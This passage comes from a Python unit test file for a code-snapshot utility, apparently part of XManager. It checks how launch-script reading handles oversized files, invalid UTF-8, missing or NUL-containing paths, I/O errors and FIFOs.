            over_res.launch_script_url, "https://github.com/google/xmc/blob/abc/huge.py"
        )
        self.assertTrue(any("exceeds" in msg for msg in logs.output))

    def test_multibyte_utf8_and_unreadable_launch_script_paths(self) -> None:
        script = self.root / "unicode.py"
        script.write_bytes(b"# \xe2\x9c\x93 \xff\xfe\n")
        with (
            self.subTest(case="multibyte_utf8"),
            mock.patch.object(sys, "argv", ["xmanager", "launch", str(script)]),
        ):
            res = snapshot_code.snapshot_launch_script(snapshot_code.RepoStateSnapshot())
            self.assertEqual(res.launch_script_content, "# \u2713 \ufffd\ufffd\n")

        missing = str(self.root / "missing.py")
        for label, path in (("missing", missing), ("nul_byte", f"{self.root}/bad\x00.py")):
            with (
                self.subTest(case=label),
                mock.patch.object(sys, "argv", ["xmanager", "launch", path]),
            ):
                res = snapshot_code.snapshot_launch_script(snapshot_code.RepoStateSnapshot())
                self.assertEqual(res.launch_script_path, path)
                self.assertIsNone(res.launch_script_content)

        with (
            self.subTest(case="post_open_oserror"),
            mock.patch.object(sys, "argv", ["xmanager", "launch", str(script)]),
            mock.patch.object(os, "fstat", side_effect=OSError("io error")),
        ):
            res = snapshot_code.snapshot_launch_script(snapshot_code.RepoStateSnapshot())
            self.assertIsNone(res.launch_script_content)

    def test_fdopen_oserror_closes_file_descriptor(self) -> None:
        script = self.root / "fdopen_fail.py"
        script.write_text("pass\n", encoding="utf-8")
        with (
            mock.patch.object(sys, "argv", ["xmanager", "launch", str(script)]),
            mock.patch.object(os, "open", return_value=99),
            mock.patch.object(os, "fdopen", side_effect=OSError("fdopen failed")),
            mock.patch.object(os, "close") as close_mock,
        ):
            res = snapshot_code.snapshot_launch_script(snapshot_code.RepoStateSnapshot())

        self.assertIsNone(res.launch_script_content)
        close_mock.assert_called_once_with(99)

    def test_non_regular_file_fifo_returns_none_without_blocking(self) -> None:
        if not hasattr(os, "mkfifo"):
            self.skipTest("os.mkfifo is not supported on this platform")
        fifo_path = self.root / "pipe.py"
        os.mkfifo(fifo_path)
        with (
            mock.patch.object(sys, "argv", ["xmanager", "launch", str(fifo_path)]),
            self.assertLogs(snapshot_code._LOGGER, level="WARNING") as logs,
        ):
            result = snapshot_code.snapshot_launch_script(snapshot_code.RepoStateSnapshot())

        self.assertIsNone(result.launch_script_content)
        self.assertTrue(any("non-regular" in msg for msg in logs.output))


if __name__ == "__main__":
    unittest.main()
